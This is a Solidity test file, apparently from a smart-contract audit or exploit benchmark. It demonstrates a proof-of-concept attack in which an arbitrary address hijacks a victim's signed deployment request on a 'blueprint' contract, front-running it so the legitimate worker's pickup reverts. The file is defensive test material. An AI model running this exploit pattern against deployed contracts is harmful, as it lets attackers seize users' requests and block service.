// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L07_r1 is ExhibitHarness {
    bytes32 constant PROJ_A = keccak256("projA");
    bytes32 constant PROJ_B = keccak256("projB");
    string constant PROP = "base64Proposal";
    string constant URL = "https://server";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address relayer = address(0xBEEF);
        address victim = vm.addr(0xA11CE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Legit request B (victim submits directly)
        bytes32 reqB = _createDirect(victim, PROJ_B);

        // Victim-signed request A submitted by neutral relayer (WithSig path)
        bytes32 reqA = _createWithSig(relayer, victim, PROJ_A);

        // Before probe: legitimate worker picks up request B (must succeed)
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ_B, reqB)
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: arbitrary attacker hijacks victim's request A
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(PROJ_A, reqA);

        // After probe: legitimate worker tries to pick up fresh request A (must revert)
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", PROJ_A, reqA)
        );
        assertFalse(okAfter, "after probe should revert");
    }

    function _createDirect(address user, bytes32 pid) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, PROP, URL);
    }

    function _createWithSig(address relayer, address victim, bytes32 pid) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROP, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        return blueprint.createProjectIDAndDeploymentRequestWithSig(pid, PROP, URL, sig);
    }
}
